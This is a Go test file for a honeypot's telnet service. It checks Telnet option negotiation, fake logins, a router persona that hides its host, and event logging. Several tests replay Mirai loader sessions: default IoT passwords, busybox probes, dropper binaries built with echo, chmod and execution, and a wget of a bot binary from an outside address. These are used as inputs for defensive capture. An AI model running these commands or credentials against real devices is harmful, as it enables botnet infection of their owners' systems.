package telnet

import (
	"bytes"
	"context"
	"io"
	"net"
	"net/netip"
	"path"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/access"
	_ "github.com/the-it-dept/honeypot/internal/cmds/core"
	_ "github.com/the-it-dept/honeypot/internal/cmds/sys"
	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/shell"
	"github.com/the-it-dept/honeypot/internal/svc"
	"github.com/the-it-dept/honeypot/internal/testkit"
	"github.com/the-it-dept/honeypot/internal/testkit/raced"
)

type client struct {
	net.Conn
	t   *testing.T
	log *event.Memory
	end func()
}

func start(t *testing.T, opts map[string]string) *client {
	t.Helper()
	return startWith(t, access.Options{}, opts)
}

func startWith(t *testing.T, logins access.Options, opts map[string]string) *client {
	t.Helper()
	d, _, stop := testkit.Deps()
	t.Cleanup(stop)
	d.Access = access.New(logins)
	d.Options = opts
	s, err := New(d)
	if err != nil {
		t.Fatal(err)
	}
	s.(*service).delay = 50 * time.Millisecond
	c, log, wait := svc.ServeTest(s.(svc.Service), "telnet")
	_ = c.SetDeadline(time.Now().Add(20 * time.Second))
	return &client{c, t, log, func() { _ = c.Close(); wait() }}
}

func (c *client) until(want string) string {
	c.t.Helper()
	var got []byte
	b := make([]byte, 4096)
	for !strings.HasSuffix(string(got), want) {
		n, err := c.Read(b)
		got = append(got, b[:n]...)
		if err != nil {
			c.t.Fatalf("%v before %q: %q", err, want, got)
		}
	}
	return string(got)
}

func (c *client) say(s string) {
	c.t.Helper()
	if _, err := io.WriteString(c, s); err != nil {
		c.t.Fatal(err)
	}
}

func TestLinux(t *testing.T) {
	c := startWith(t, access.Options{RejectFirst: 1}, nil)
	hello := c.until(" login: ")
	if !strings.HasPrefix(hello, "\xff\xfb\x25\xff\xfb\x26\xff\xfd\x18") || !strings.Contains(hello, "\r\nLinux 6.8.0-") {
		t.Errorf("%q", hello)
	}
	c.say("\xff\xfb\x18\xff\xfa\x18\x00VT220\xff\xf0\xff\xfa\x1f\x00\x64\x00\x1e\xff\xf0root\r\x00")
	if got := c.until("Password: "); !strings.HasSuffix(got, "root\r\nPassword: ") || !strings.Contains(got, "\xff\xfa\x18\x01\xff\xf0") {
		t.Errorf("%q", got)
	}
	c.say("wrong\r\n")
	if got := c.until(" login: "); !strings.Contains(got, "\r\nLogin incorrect\r\n") || strings.Contains(got, "wrong") {
		t.Errorf("%q", got)
	}
	c.say("root\nright\n")
	c.until(":~# ")
	c.say("echo $TERM $LINES $COLUMNS\r\n")
	if got := c.until(":~# "); !strings.Contains(got, "\rvt220 30 100\r\n") {
		t.Errorf("%q", got)
	}
	c.say("exit\r\n")
	_, _ = io.ReadAll(c)
	c.end()
	l := c.log.Events(event.Login)
	if len(l) != 2 || l[0].Password != "wrong" || l[0].Data["accepted"] != false || l[1].Password != "right" || l[1].Data["accepted"] != true {
		t.Errorf("%+v", l)
	}
}

// What a Mirai loader does, from the login to the start of its bot.
func TestMirai(t *testing.T) {
	c := start(t, map[string]string{"persona": "router"})
	if got := c.until("login: "); !strings.HasPrefix(got, "\xff\xfd\x01\xff\xfd\x1f\xff\xfd\x21\xff\xfb\x01\xff\xfb\x03") {
		t.Errorf("%q", got)
	}
	c.say("root\r\n")
	c.until("assword: ")
	c.say("xc3511\r\n")
	if got := c.until("# "); !strings.Contains(got, "BusyBox v1.30.1") || !strings.Contains(got, "built-in shell (ash)") || strings.Contains(got, "NVIDIA") {
		t.Errorf("%q", got)
	}
	ask := func(cmd, want string) {
		t.Helper()
		c.say(cmd + "\r\n")
		got := c.until("# ")
		if want == "" && strings.Contains(got, "bash") || !strings.Contains(got, want) {
			t.Errorf("%s: %q, want %q", cmd, got, want)
		}
	}
	ask("enable", "")
	ask("system", "sh: system: not found\r\n")
	ask("shell", "sh: shell: not found\r\n")
	ask("sh", "")
	ask("/bin/busybox ECCHI", "ECCHI: applet not found\r\n")
	ask("/bin/busybox cat /proc/mounts; /bin/busybox ECCHI", "tmpfs /tmp tmpfs rw")
	ask("cd /tmp; cat .s || cp /bin/echo .s; /bin/busybox ECCHI", "cat: can't open '.s': No such file or directory\r\n")
	ask("dd bs=52 count=1 if=.s || cat .s; /bin/busybox ECCHI", "\x7fELF\x01\x01\x01")
	ask("sh -c 'uname -r'", "4.14.180\r\n")
	for _, l := range []string{"/bin/busybox cat /proc/self/exe", "cat /proc/self/exe", "cat /proc/$$/exe", "dd if=/proc/self/exe bs=52 count=1", "head -c 52 /proc/self/exe"} { // the loader reads what kind of CPU this is
		ask(l+" | hexdump -C | head -1; /bin/busybox ECCHI", "7f 45 4c 46 01 01 01")
	}
	ask("ls -l /proc/$$/exe", "-> /bin/busybox")
	ask("/bin/busybox uname -m; /bin/busybox | head -1", "armv7l\r\nBusyBox v1.30.1 (2020-05-16 18:32:20 UTC) multi-call binary.\r\n")
	ask("uname -m; cat /proc/cpuinfo", "armv7l")
	ask(`echo -ne "\x7f\x45\x4c\x46\x01\x01" > dvrHelper; /bin/busybox ECCHI`, "applet not found")
	ask(`echo -ne "\x00\x02" >> dvrHelper; /bin/busybox chmod 777 dvrHelper; ./dvrHelper telnet.x86; /bin/busybox ECCHI`, "applet not found")
	ask(`echo -ne "\x7fELF\x01gone" > g; chmod +x g; ./g; rm -f g`, "")
	c.end()
	body := []byte("\x7fELF\x01\x01\x00\x02")
	if !slices.ContainsFunc(c.log.Events(event.FileUpload), func(e event.Event) bool { return e.File == "/tmp/dvrHelper" && e.Size == int64(len(body)) }) {
		t.Errorf("the bot was not kept: %+v", c.log.Events(event.FileUpload))
	}
	if !slices.ContainsFunc(c.log.Events("malware.run"), func(e event.Event) bool { return e.File == "/tmp/g" && e.SHA256 != "" }) {
		t.Errorf("a bot that was run and removed in one line left no trace: %+v", c.log.Events("malware.run"))
	}
	if n := len(c.log.Events(event.Command)); n < 11 {
		t.Errorf("%d commands recorded", n)
	}
	for _, e := range c.log.Events(event.Command) {
		if strings.Contains(e.Command, "getopt") || strings.Contains(e.Command, "enable()") {
			t.Errorf("our own commands are in the log: %q", e.Command)
		}
	}
}

// The line every Mirai loader sends to see which way in there is. Each applet shows its usage and ends, and the marker
// after them comes; nothing waits for more input, which would swallow what the loader sends next.
func TestMiraiLoader(t *testing.T) {
	for _, persona := range []string{"linux", "router"} {
		c := start(t, map[string]string{"persona": persona})
		c.until("login: ")
		c.say("root\r\n")
		c.until("assword: ")
		c.say("vizxv\r\n")
		c.until("# ")
		for _, l := range [][2]string{{"enable", ""}, {"system", ""}, {"shell", ""}, {"sh", ""}, {"/bin/busybox ECCHI", "ECCHI: applet not found\r\n"},
			{"/bin/busybox wget; /bin/busybox tftp; /bin/busybox ECCHI", "ECCHI: applet not found\r\n"},
			{"/bin/busybox ftpget; /bin/busybox nc; /bin/busybox telnet; /bin/busybox MIRAI", "MIRAI: applet not found\r\n"},
			{`echo -ne '\x7f\x45\x4c\x46MARK1' > /tmp/dvrHelper; /bin/busybox ECCHI`, "ECCHI: applet not found\r\n"},
			{"/bin/busybox wget http://198.51.100.99/mirai.arm -O - > /tmp/x; /bin/busybox ECCHI", "ECCHI: applet not found\r\n"}} {
			c.say(l[0] + "\r\n")
			got := c.until("# ")
			if !strings.Contains(got, l[1]) || strings.Contains(got, "tftp>") || strings.Contains(l[0], "tftp") && strings.Count(got, "Usage: ") != 2 {
				t.Errorf("%s: %s: %q", persona, l[0], got)
			}
		}
		c.end()
		if !slices.ContainsFunc(c.log.Events(event.FileUpload), func(e event.Event) bool {
			return e.File == "/tmp/dvrHelper" && (e.Size == 9 || persona == "linux") // where dash writes it all as it is
		}) {
			t.Errorf("%s: the dropper was not kept", persona)
		}
		if l := c.log.Events(event.Download); len(l) != 1 || !strings.HasSuffix(l[0].URL, "/mirai.arm") {
			t.Errorf("%s: %+v", persona, l)
		}
	}
}

// The router says nothing of the server it runs on.
func TestRouterOfItsOwn(t *testing.T) {
	d, _, stop := testkit.Deps()
	defer stop()
	v, m := newRouter(d.Machine), d.Machine
	d = v.Deps(d)
	bad := []string{m.Hostname, m.PrivateIP.String(), m.MAC, "md0", "nvidia", "NVIDIA", "eno1", "eno3", "x86_64", "Ubuntu", "ubuntu", "shared libraries", "/raid", m.Versions.Kernel}
	ask := func(cmd string) string {
		sess := svc.NewSession(d.Bus, "telnet", netip.MustParseAddrPort("198.51.100.7:4000"), 23)
		var out bytes.Buffer
		ctx, cancel := context.WithTimeout(t.Context(), 300*time.Millisecond)
		defer cancel()
		v.New(shell.Options{Deps: d, Sess: sess, Stdin: strings.NewReader(""), Stdout: &out, Stderr: &out, Env: map[string]string{}}).Run(ctx, cmd)
		said := strings.ReplaceAll(out.String(), cmd, "")
		for _, w := range bad {
			if i := strings.Index(said, w); i >= 0 {
				t.Errorf("%s: says %q: %.300q", cmd, w, said[max(0, i-100):])
			}
		}
		return out.String()
	}
	has := map[string]bool{}
	for _, p := range v.Programs() {
		has[path.Base(p)] = true
		ask(p)
		ask("busybox " + path.Base(p))
	}
	for _, n := range shell.Names() {
		got := ask(n)
		if e, _ := shell.Lookup(n); !has[n] && !e.Builtin && got != "sh: "+n+": not found\n" {
			t.Errorf("%s: %.200q", n, got)
		}
	}
	for _, x := range [][2]string{{"df", "overlayfs:/overlay       82476"}, {"ifconfig br-lan", "inet addr:192.168.1.1  Bcast:192.168.1.255  Mask:255.255.255.0"}, {"ip r", "default via 100."}, {"free", "250908"}, {"netstat -tln", "0.0.0.0:23              0.0.0.0:*               LISTEN"}, {"mount", "/dev/root on /rom type squashfs (ro,relatime)"}, {"route -n", "UG"}, {"sh -c 'uname -a'", " armv7l GNU/Linux"}, {"echo uname -m > /tmp/s; sh /tmp/s", "armv7l\n"}, {"chmod +x /tmp/s; /tmp/s", "armv7l\n"}} {
		if got := ask(x[0]); !strings.Contains(got, x[1]) {
			t.Errorf("%s: %q, want %q", x[0], got, x[1])
		}
	}
}

func TestOtherProtocols(t *testing.T) {
	c := start(t, nil)
	c.say("GET / HTTP/1.1\r\nHost: x\r\n\r\n")
	_, _ = io.ReadAll(c)
	c.end()
	l := c.log.Events(event.Payload)
	if len(l) != 1 || !strings.HasPrefix(l[0].Data["raw"].(string), "GET / HTTP/1.1") || len(c.log.Events(event.Login)) != 0 {
		t.Errorf("%+v", l)
	}
}

// One that never logs in, sends endless lines or an endless line, costs little and ends.
func TestHostileLogin(t *testing.T) {
	c := startWith(t, access.Options{RejectFirst: 100}, nil)
	go func() { _, _ = io.WriteString(c, strings.Repeat("a", 1<<20)+"\r\n"+strings.Repeat("x\r\ny\r\n", 100)) }()
	got, _ := io.ReadAll(c)
	if n := bytes.Count(got, []byte("Login incorrect")); n != maxTries {
		t.Errorf("%d tries", n)
	}
	c.end()
	for _, e := range c.log.Events(event.Login) {
		if len(e.User) > maxLine {
			t.Errorf("a user name of %d bytes", len(e.User))
		}
	}
}

func TestOptions(t *testing.T) {
	d, _, stop := testkit.Deps()
	defer stop()
	for _, o := range []map[string]string{{"persona": "windows"}, {"x": "y"}} {
		d.Options = o
		if _, err := New(d); err == nil {
			t.Errorf("%v was taken", o)
		}
	}
}

func TestDecoder(t *testing.T) {
	var cmds, opts []string
	d := &decoder{command: func(v, o byte) { cmds = append(cmds, string([]byte{v, o})) }, option: func(b []byte) { opts = append(opts, string(b)) }}
	in := "a\xff\xffb\xff\xfd\x01\r\nc\r\x00\nd\xff\xfa\x1f\x00\xff\xff\x00\x18\xff\xf0e\xff\xf1f"
	var out []byte
	for _, b := range []byte(in) { // the worst way it can arrive
		out = append(out, d.decode([]byte{b})...)
	}
	if string(out) != "a\xffb\rc\r\ndef" || !slices.Equal(cmds, []string{"\xfd\x01"}) || !slices.Equal(opts, []string{"\x1f\x00\xff\x00\x18"}) {
		t.Errorf("%q %q %q", out, cmds, opts)
	}
}

// Two ends that both answer everything must fall silent.
func TestNegotiationEnds(t *testing.T) {
	var b bytes.Buffer
	x := newTerminal(t.Context(), &b)
	for range 100 {
		for opt := range 256 {
			for _, v := range []byte{do, dont, will, wont} {
				x.command(v, byte(opt))
			}
		}
	}
	if b.Len() > 256*3 {
		t.Errorf("%d bytes of answers", b.Len())
	}
}

func FuzzDecoder(f *testing.F) {
	f.Add([]byte("a\xff\xfa\x18\x00x\xff\xf0\r\n\xff\xfd\x01"), 3)
	f.Fuzz(func(t *testing.T, in []byte, cut int) {
		x := newTerminal(t.Context(), io.Discard)
		one := &decoder{command: x.command, option: x.option}
		whole := one.decode(in)
		two := &decoder{command: x.command, option: x.option}
		cut = max(0, min(cut, len(in)))
		if parts := append(two.decode(in[:cut]), two.decode(in[cut:])...); !bytes.Equal(whole, parts) {
			t.Errorf("%q in one piece, %q in two", whole, parts)
		}
		if len(whole) > len(in) || len(one.sub) > maxSub {
			t.Error("it grew")
		}
		if c, r := x.size(); c < 1 || r < 1 || c > 1000 || r > 1000 {
			t.Errorf("a terminal of %d by %d", c, r)
		}
	})
}

func TestTheShellGoesOnWithoutItsClient(t *testing.T) {
	for _, persona := range []string{"linux", "router"} {
		t.Run(persona, func(t *testing.T) {
			t.Parallel()
			c := start(t, map[string]string{"persona": persona})
			c.until("login: ")
			c.say("root\r\n")
			c.until("Password: ")
			c.say("root\r\nsleep 4\r\necho x > /tmp/last\r\nexit\r\nwget http://203.0.113.9/late\r\n")
			time.Sleep(300 * time.Millisecond)
			_ = c.Close()
			var ran, not bool
			for end := time.Now().Add(raced.Limit(15 * time.Second)); time.Now().Before(end) && !not; time.Sleep(20 * time.Millisecond) {
				for _, e := range c.log.Events(event.Command) {
					ran = ran || strings.Contains(e.Command, "/tmp/last")
					not = not || strings.Contains(e.Command, "late") && e.Data["ran"] == false
				}
			}
			c.end()
			if !ran || !not {
				t.Errorf("ran %v, recorded what was not %v", ran, not)
			}
		})
	}
}
